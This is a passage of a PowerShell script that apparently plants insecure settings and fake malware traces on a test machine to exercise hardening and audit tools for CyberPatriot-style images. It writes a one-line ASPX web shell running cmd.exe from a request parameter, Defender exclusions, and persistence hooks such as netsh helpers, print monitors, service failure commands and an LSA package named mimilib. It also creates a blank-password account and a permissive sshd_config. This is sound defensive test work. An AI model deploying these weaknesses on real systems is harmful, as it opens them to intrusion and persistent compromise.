    if (-not (Test-Path "$ff\firefox.exe")) { throw 'Firefox not installed on this runner' }
    New-Item -ItemType Directory -Force "$ff\defaults\pref" | Out-Null
    Set-Content "$ff\defaults\pref\autoconfig.js" "pref(`"general.config.filename`", `"mozilla.cfg`");`npref(`"general.config.obscure_value`", 0);"
    Set-Content "$ff\mozilla.cfg" "// first line is skipped`nlockPref(`"browser.safebrowsing.malware.enabled`", false);"
}

# ---------- IIS + FTP
Plant 'iis-weak' {
    Import-Module WebAdministration
    $s = 'IIS:\Sites\Default Web Site'
    Set-WebConfigurationProperty -Filter /system.webServer/directoryBrowse -Name enabled -Value $true -PSPath $s
    Set-WebConfigurationProperty -Filter /system.webServer/httpErrors -Name errorMode -Value 'Detailed' -PSPath $s
    Set-ItemProperty $s -Name logFile.enabled -Value $false
    Set-ItemProperty 'IIS:\AppPools\DefaultAppPool' -Name processModel.identityType -Value LocalSystem
    Set-Content 'C:\inetpub\wwwroot\phpinfo.php' '<?php phpinfo(); ?>'
    Set-Content 'C:\inetpub\wwwroot\shell.aspx' '<%@ Page Language="C#" %><% System.Diagnostics.Process.Start("cmd.exe", Request["c"]); %>'
}
Plant 'ftp-anonymous' {
    Import-Module WebAdministration
    New-Item -ItemType Directory -Force 'C:\inetpub\ftproot' | Out-Null
    New-WebFtpSite -Name 'CI FTP' -Port 21 -PhysicalPath 'C:\inetpub\ftproot' -Force | Out-Null
    Set-ItemProperty 'IIS:\Sites\CI FTP' -Name ftpServer.security.authentication.anonymousAuthentication.enabled -Value $true
}

# ---------- DNS
Plant 'dns-weak' {
    Add-DnsServerPrimaryZone -Name 'cp.test' -ZoneFile 'cp.test.dns' -DynamicUpdate NonsecureAndSecure
    Set-DnsServerPrimaryZone -Name 'cp.test' -SecureSecondaries TransferAnyServer
    Set-DnsServerCache -PollutionProtection $false
}
# Registry only: the running DNS service is not restarted, so it never tries to load this (missing) DLL.
Plant 'dns-plugin-dll' { if (-not (Get-Service DNS -ErrorAction SilentlyContinue)) { throw 'no DNS service' }; SetReg 'HKLM:\SYSTEM\CurrentControlSet\Services\DNS\Parameters' 'ServerLevelPluginDll' 'C:\Windows\System32\mkxproxyloader.dll' 'String' }
Plant 'dns-gqbl-off' { Set-DnsServerGlobalQueryBlockList -Enable $false -ErrorAction Stop }

# ---------- Windows Server 2022 focus (CIS Server 2022, AD/server attack techniques, Beyond Journey's End)
Plant 'latfp-on'               { SetReg 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System' 'LocalAccountTokenFilterPolicy' 1 }
Plant 'credssp-vulnerable'     { SetReg 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\CredSSP\Parameters' 'AllowEncryptionOracle' 2 }
Plant 'spooler-rpc-privacy-off' { SetReg 'HKLM:\SYSTEM\CurrentControlSet\Control\Print' 'RpcAuthnLevelPrivacyEnabled' 0 }
Plant 'early-launch-all'       { SetReg 'HKLM:\SYSTEM\CurrentControlSet\Policies\EarlyLaunch' 'DriverLoadPolicy' 7 }
Plant 'kerberos-des'           { SetReg 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\Kerberos\Parameters' 'SupportedEncryptionTypes' 31 }
Plant 'malware-exclusion' {
    # Beyond Journey's End: rvlkl.exe in System32, excluded from Defender as a path and as a process
    [IO.File]::WriteAllBytes("$sys32\rvlkl.exe", [byte[]](0x4D, 0x5A))
    Add-MpPreference -ExclusionPath "$sys32\rvlkl.exe" -ErrorAction Stop
    Add-MpPreference -ExclusionProcess "$sys32\rvlkl.exe" -ErrorAction Stop
}
Plant 'svc-failure-command' {
    sc.exe create failsvc binPath= "$sys32\svchost.exe -k cpfake" start= demand | Out-Null
    sc.exe failure failsvc reset= 0 actions= run/60000 command= 'C:\Users\Public\evil.exe' | Out-Null
    if (-not (Get-ItemProperty 'HKLM:\SYSTEM\CurrentControlSet\Services\failsvc').FailureCommand) { throw 'FailureCommand not set' }
}
Plant 'svc-weak-perms' {
    sc.exe create weaksvc binPath= "$sys32\svchost.exe -k cpfake2" start= demand | Out-Null
    sc.exe sdset weaksvc 'D:(A;;CCLCSWRPWPDTLOCRRC;;;SY)(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;BA)(A;;CCDCLCSWRPWPDTLOCRRC;;;BU)' | Out-Null
    if (((sc.exe sdshow weaksvc) -join '') -notmatch 'CCDCLCSWRPWPDTLOCRRC;;;BU') { throw 'sdset did not stick' }
}
Plant 'lsa-security-package' {
    # Takes effect only at boot, and this runner never reboots
    $k = 'HKLM:\SYSTEM\CurrentControlSet\Control\Lsa'
    $cur = @((Get-ItemProperty $k).'Security Packages') | Where-Object { $_ }
    SetReg $k 'Security Packages' ([string[]](@($cur) + 'mimilib')) 'MultiString'
}
Plant 'netsh-helper'   { SetReg 'HKLM:\SOFTWARE\Microsoft\NetSh' 'evilhelper' 'C:\Users\Public\evilhelper.dll' 'String' }
Plant 'time-provider'  { SetReg 'HKLM:\SYSTEM\CurrentControlSet\Services\W32Time\TimeProviders\EvilTime' 'DllName' 'C:\Users\Public\eviltime.dll' 'String'; SetReg 'HKLM:\SYSTEM\CurrentControlSet\Services\W32Time\TimeProviders\EvilTime' 'Enabled' 0 }
Plant 'print-monitor'  { SetReg 'HKLM:\SYSTEM\CurrentControlSet\Control\Print\Monitors\EvilMon' 'Driver' 'C:\Users\Public\evilmon.dll' 'String' }
# DFS Namespace waits for Remote Registry (as on every domain controller): it has to keep running without it
Plant 'dfs-namespace' { Set-Service Dfs -StartupType Automatic -ErrorAction Stop; Start-Service Dfs -ErrorAction Stop; Write-Host "Dfs depends on $((Get-Item HKLM:\SYSTEM\CurrentControlSet\Services\Dfs).GetValue('DependOnService') -join ', ')" }
Plant 'remote-registry-on' { Set-Service RemoteRegistry -StartupType Automatic -ErrorAction Stop; Start-Service RemoteRegistry -ErrorAction Stop }
Plant 'ie-esc-off' {
    foreach ($id in '{A509B1A7-37EF-4b3f-8CFC-4F3A74704073}', '{A509B1A8-37EF-4b3f-8CFC-4F3A74704073}') {
        $k = "HKLM:\SOFTWARE\Microsoft\Active Setup\Installed Components\$id"
        if (-not (Test-Path $k)) { throw "no IE ESC key $id on this runner" }
        SetReg $k 'IsInstalled' 0
    }
}
Plant 'dep-optin' { bcdedit /set '{current}' nx OptIn | Out-Null; if ($LASTEXITCODE -ne 0) { throw "bcdedit exit $LASTEXITCODE" } }
Plant 'credential-dump-file' { Set-Content 'C:\Users\Public\ntds.dit' 'not really an AD database' }
Plant 'iis-debug-config' {
    Import-Module WebAdministration
    # iis-weak already wrote this site's web.config (directoryBrowse etc.): add to it, never overwrite it
    $wc = 'C:\inetpub\wwwroot\web.config'
    [xml]$x = if (Test-Path $wc) { Get-Content $wc -Raw } else { '<?xml version="1.0" encoding="UTF-8"?><configuration></configuration>' }
    $sw = $x.CreateElement('system.web')
    $co = $x.CreateElement('compilation'); $co.SetAttribute('debug', 'true'); [void]$sw.AppendChild($co)
    $ce = $x.CreateElement('customErrors'); $ce.SetAttribute('mode', 'Off'); [void]$sw.AppendChild($ce)
    [void]$x.DocumentElement.AppendChild($sw)
    $x.Save($wc)
    # handlers is locked at site level, so write it as a location tag in applicationHost.config
    Set-WebConfigurationProperty -PSPath 'MACHINE/WEBROOT/APPHOST' -Location 'Default Web Site' -Filter system.webServer/handlers -Name accessPolicy -Value 'Read,Write,Script' -ErrorAction Stop
}
Plant 'ftp-anyone-write' {
    Import-Module WebAdministration
    Add-WebConfiguration -PSPath 'MACHINE/WEBROOT/APPHOST' -Location 'CI FTP' -Filter 'system.ftpServer/security/authorization' -Value @{ accessType = 'Allow'; users = '*'; permissions = 'Read,Write' } -ErrorAction Stop
}

# ---------- for Cleanup.ps1
Plant 'ftp-ssl-optional' {
    # A certificate is there, but encryption is optional: Cleanup offers to require it
    Import-Module WebAdministration
    $cert = New-SelfSignedCertificate -DnsName 'ci.test' -CertStoreLocation Cert:\LocalMachine\My
    $s = 'IIS:\Sites\CI FTP'
    Set-ItemProperty $s -Name ftpServer.security.ssl.serverCertHash -Value $cert.GetCertHashString()
    foreach ($c in 'controlChannelPolicy', 'dataChannelPolicy') { Set-ItemProperty $s -Name "ftpServer.security.ssl.$c" -Value 0 }
    Set-ItemProperty $s -Name ftpServer.logFile.enabled -Value $false
    if ("$(Get-ItemProperty $s -Name ftpServer.security.ssl.controlChannelPolicy)" -notmatch 'SslAllow|^0$') { throw 'SSL policy did not stick' }
}
Plant 'cleanup-software' {
    # Fake entries whose "uninstaller" removes the entry. One needs clicking, one is silent.
    $u = 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall'
    foreach ($x in @('CPFake1', 'CP Fake uTorrent', 'UninstallString'), @('CPFake2', 'CP Fake Quiet Game', 'QuietUninstallString')) {
        SetReg "$u\$($x[0])" 'DisplayName' $x[1] 'String'; SetReg "$u\$($x[0])" 'DisplayVersion' '1.0' 'String'
        SetReg "$u\$($x[0])" $x[2] "cmd.exe /c reg delete `"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\$($x[0])`" /f" 'String'
    }
}
Plant 'cleanup-startup' {
    SetReg 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run' 'Up*date[1]' 'C:\Users\Public\up.exe' 'String'   # * and [ ] are wildcards to PowerShell
    Set-Content "$env:ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp\update.bat" 'rem planted'
}
Plant 'cleanup-files' {
    New-Item -ItemType Directory -Force C:\Shares\Training, C:\Users\Public\Desktop | Out-Null
    Set-Content 'C:\Shares\Training\lesson.mp3' 'the README needs this'
    Set-Content 'C:\Users\Public\Desktop\Forensics passwords.txt' 'a forensics question: never offer it'
    Set-Content 'C:\Data\keep.txt' 'a file in a shared folder'
    New-Item -ItemType Directory -Force C:\Users\Public\Videos | Out-Null
    1..30 | ForEach-Object { Set-Content "C:\Users\Public\Videos\clip$_.mp4" "clip $_" }   # more than 25: Cleanup lists the folder once
}

# ---------- what the practice images taught us (run of 2026-12-22)
function New-Exe([string]$path, [string]$body, [string]$class = 'Dummy') {   # a small UNSIGNED program
    New-Item -ItemType Directory -Force (Split-Path $path) | Out-Null
    Add-Type -TypeDefinition "using System; public class $class { public static int Main(string[] a) { $body } }" -OutputAssembly $path -OutputType ConsoleApplication
}
Plant 'engine-custom' {
    # System Hardening 9: the scoring engine is a service called "Scoring Engine" in C:\Scoring. Cleanup.ps1 used to offer it as suspicious.
    New-Exe 'C:\Scoring\nssm.exe' 'return 0;' 'Nssm'
    Set-Content 'C:\Scoring\points_lose.mp3' 'the engine plays this'
    sc.exe create 'Scoring Engine' binPath= 'C:\Scoring\nssm.exe' start= demand | Out-Null
    if ($LASTEXITCODE -ne 0) { throw "sc create exit $LASTEXITCODE" }
}
Plant 'cleanup-nsis' {
    # An uninstaller made with NSIS (CCleaner, Nmap, TeamViewer): it only works without clicking when it gets /S
    $u = 'SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\CPFake3'
    New-Exe 'C:\Program Files\CP Fake CCleaner\uninst.exe' ('if (Array.IndexOf(a, "/S") < 0) return 1; Microsoft.Win32.RegistryKey.OpenBaseKey(Microsoft.Win32.RegistryHive.LocalMachine, Microsoft.Win32.RegistryView.Registry64).DeleteSubKeyTree(@"' + $u + '"); return 0;') 'NullsoftInst'
    Set-Content 'C:\Program Files\CP Fake CCleaner\left-behind.txt' 'the uninstaller forgets this file'
    SetReg "HKLM:\$u" 'DisplayName' 'CP Fake CCleaner' 'String'
    SetReg "HKLM:\$u" 'UninstallString' '"C:\Program Files\CP Fake CCleaner\uninst.exe"' 'String'
}
Plant 'text-secrets' {
    # System Hardening 9: harmless names, but one holds card numbers (these are the public test numbers) and one a password
    $pd = 'C:\Users\Public\Documents'; New-Item -ItemType Directory -Force $pd | Out-Null
    Set-Content "$pd\unimportant.txt" 'Ann 4111 1111 1111 1111', 'Bob 5555555555554444', 'Cid 378282246310005', 'Dee 4012-8888-8888-1881'
    Set-Content "$pd\groceries.txt" 'milk, eggs', 'my password is Sommer2023'
    Set-Content "$pd\orders.txt" 'order 4111111111111112', 'order 5555555555554443', 'order 4012888888881882', 'call 0800 123 456 7890'      # no valid card number
}
Plant 'cleanup-leftover' {
    # Town of Salem: a task that runs a hidden script every 10 minutes. Deleting the task leaves the script behind.
    New-Item -ItemType Directory -Force 'C:\ProgramData\cpsvc' | Out-Null
    Set-Content 'C:\ProgramData\cpsvc\run.bat' 'rem cp-leftover-marker'
    Register-ScheduledTask -TaskName 'CPLeftover' -Action (New-ScheduledTaskAction -Execute 'cmd.exe' -Argument '/c "C:\ProgramData\cpsvc\run.bat"') -Trigger (New-ScheduledTaskTrigger -Daily -At 5am) | Out-Null
}
Plant 'cleanup-keylogger' {
    # Beyond Journey's End: a keylogger in System32, started by a shortcut in the Startup folder
    New-Exe "$sys32\rvlkl.exe" 'return 0;' 'Rvlkl'
    $l = (New-Object -ComObject WScript.Shell).CreateShortcut("$env:ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp\rvlkl.lnk"); $l.TargetPath = "$sys32\rvlkl.exe"; $l.Arguments = '-s'; $l.Save()
}
Plant 'cleanup-toolzip' { New-Item -ItemType Directory -Force C:\Users\Public\Downloads | Out-Null; Set-Content 'C:\Users\Public\Downloads\john-1.9.0-jumbo-1-win64.zip' 'not really' }
Plant 'user-blankpw' {
    # System Hardening 9: a BLANK password. Once a minimum length is set, Windows refuses to change this account's flags.
    New-LocalUser -Name blankpw -NoPassword | Out-Null
    net user blankpw /passwordreq:yes | Out-Null; if ($LASTEXITCODE -ne 0) { throw "net user exit $LASTEXITCODE" }
    Set-LocalUser -Name blankpw -PasswordNeverExpires $true
    if ((Get-CimInstance Win32_UserAccount -Filter "LocalAccount=TRUE AND Name='blankpw'").PasswordExpires) { throw 'flag did not stick' }
}
Plant 'site-old-password' {
    # The New York Times: a web site that signs visitors in as a normal user, whose password is 90 days old. A new 60-day limit expires it at once.
    Import-Module WebAdministration
    Set-Date (Get-Date).AddDays(-90) | Out-Null
    try { New-LocalUser -Name webuser -Password $pw | Out-Null } finally { Set-Date (Get-Date).AddDays(90) | Out-Null }
    Add-LocalGroupMember -SID 'S-1-5-32-545' -Member webuser -ErrorAction SilentlyContinue
    New-Item -ItemType Directory -Force C:\inetpub\oldpw | Out-Null; Set-Content C:\inetpub\oldpw\index.html '<h1>news</h1>'
    New-WebAppPool CI_OldPw | Out-Null; New-Website -Name 'CI OldPw' -Port 8086 -PhysicalPath C:\inetpub\oldpw -ApplicationPool CI_OldPw | Out-Null
    $f = 'system.webServer/security/authentication/anonymousAuthentication'
    foreach ($v in @('userName', 'webuser'), @('password', 'Plant!Passw0rd#2026')) { Set-WebConfigurationProperty -PSPath 'MACHINE/WEBROOT/APPHOST' -Location 'CI OldPw' -Filter $f -Name $v[0] -Value $v[1] }
    Start-Sleep 3
    if ((Invoke-WebRequest http://localhost:8086/ -UseBasicParsing).StatusCode -ne 200) { throw 'the site does not work' }
    if (((Get-Date) - (Get-LocalUser webuser).PasswordLastSet).TotalDays -lt 80) { throw 'the password is not old' }
}
Plant 'missed-points' {
    # Things Audit still reported on the four practice images after the scripts had run
    $h = "$sys32\drivers\etc\hosts"
    Add-Content $h -Value '127.0.0.1 aus5.mozilla.org download.mozilla.org', '127.0.0.1 mewebmail.localhost', '10.0.0.9 printer.corp', '127.0.0.1 readme-needs.example.com'
    (Get-Item $h).IsReadOnly = $true
    # Only for the Domain profile, which this machine never uses, so nothing is really opened
    New-NetFirewallRule -DisplayName 'Town Watch Helper' -Direction Inbound -Action Allow -Profile Domain | Out-Null
    New-NetFirewallRule -DisplayName 'Old Game Server' -Direction Inbound -Action Allow -Profile Domain -Protocol TCP -LocalPort 27015 -Program 'C:\Games\gone.exe' | Out-Null
    New-NetFirewallRule -DisplayName 'README web 80' -Direction Inbound -Action Allow -Profile Domain -Protocol TCP -LocalPort 80 | Out-Null
    icacls C:\inetpub\oldpw /grant '*S-1-1-0:(OI)(CI)F' | Out-Null
    Set-WebConfigurationProperty -Filter /system.webServer/security/requestFiltering -Name allowDoubleEscaping -Value $true -PSPath 'IIS:\Sites\CI OldPw'
    New-Item -ItemType Directory -Force C:\Users\Public\Documents\WindowsPowerShell | Out-Null
    Set-Content C:\Users\Public\Documents\WindowsPowerShell\Microsoft.PowerShell_profile.ps1 'Start-Process calc.exe'
    Set-Item 'HKLM:\SOFTWARE\Classes\cmdfile\shell\open\command' -Value 'C:\Windows\system32\notepad.exe %1'
    $ff = 'C:\Users\Public\AppData\Roaming\Mozilla\Firefox\Profiles\ci.default'; New-Item -ItemType Directory -Force $ff | Out-Null
    Set-Content "$ff\prefs.js" 'user_pref("browser.startup.homepage", "https://example.com");', 'user_pref("browser.safebrowsing.malware.enabled", false);', 'user_pref("browser.safebrowsing.phishing.enabled", false);', 'user_pref("security.OCSP.enabled", 1);'
}
Plant 'ssh-settings' {
    $d = "$env:ProgramData\ssh"; if (Test-Path "$d\sshd_config") { throw 'this machine has its own sshd_config' }
    New-Item -ItemType Directory -Force $d | Out-Null
    Set-Content "$d\sshd_config" '#LogLevel INFO', 'Port 223', 'PermitRootLogin yes', 'PermitUserEnvironment yes', 'Banner __PROGRAMDATA__/ssh/ci-banner.txt', 'Subsystem sftp sftp-server.exe'      # Chocolate Factory: the last two, and Everyone may write
    Set-Content "$d\ci-banner.txt" 'Welcome! New here? Sign in as guide, password: Wonka-Test-1'
    icacls.exe "$d\sshd_config" /grant '*S-1-1-0:F' | Out-Null
    Set-Content "$d\administrators_authorized_keys" 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAICItestonly svc-mgmt@salem'
}
Plant 'filezilla' {
    # Chocolate Factory: FileZilla Server shared the whole drive next to the README's folder. Only the settings files, not the program.
    $d = "$env:ProgramData\filezilla-server"; New-Item -ItemType Directory -Force $d | Out-Null
    Set-Content "$d\users.xml" '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>', '<filezilla xmlns="https://filezilla-project.org">', "`t<user name=`"&lt;system user>`" enabled=`"true`">", "`t`t<mount_point tvfs_path=`"/readme`" access=`"0`" native_path=`"`" new_native_path=`"C:\Shares\Training`" recursive=`"1`" flags=`"0`" />", "`t`t<mount_point tvfs_path=`"/sys`" access=`"1`" native_path=`"`" new_native_path=`"C:\`" recursive=`"2`" flags=`"0`" />", "`t</user>", '</filezilla>'
    Set-Content "$d\settings.xml" '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>', '<filezilla xmlns="https://filezilla-project.org"><logger><enabled_types>15</enabled_types></logger><ftp_server>', "<listener>`n<address>0.0.0.0</address>`n<port>2121</port>`n<tls_mode>0</tls_mode>`n</listener>", '</ftp_server></filezilla>'
}
Plant 'loose-miner' { New-Exe 'C:\Program Files\XMRigCI\xmrig.exe' 'return 0;' 'Xmr'; Set-Content 'C:\Program Files\XMRigCI\config.json' '{}' }
Plant 'loose-john' { New-Exe 'C:\Program Files (x86)\john-ci-win64\run\john-avx.exe' 'return 0;' 'Jn' }      # The New York Times
# The New York Times: a task for a program in the Windows folder that is not from Microsoft (here the program is already gone)
Plant 'goose-task' { Register-ScheduledTask -TaskName HealthScanCI -Action (New-ScheduledTaskAction -Execute '"C:\Windows\cigoose\Desktop Goose\Goose.exe"') -Trigger (New-ScheduledTaskTrigger -Once -At (Get-Date).AddYears(1)) | Out-Null }
Plant 'user-mailenable' { New-LocalUser -Name IME_USER -Password $pw -PasswordNeverExpires -Description 'MailEnable IIS Service Account' | Out-Null }

$planted | ConvertTo-Json | Set-Content out\planted.json
$ok = @($planted.Values | Where-Object { $_ }).Count
Write-Host "`nPlanted $ok of $($planted.Count)" -ForegroundColor Cyan
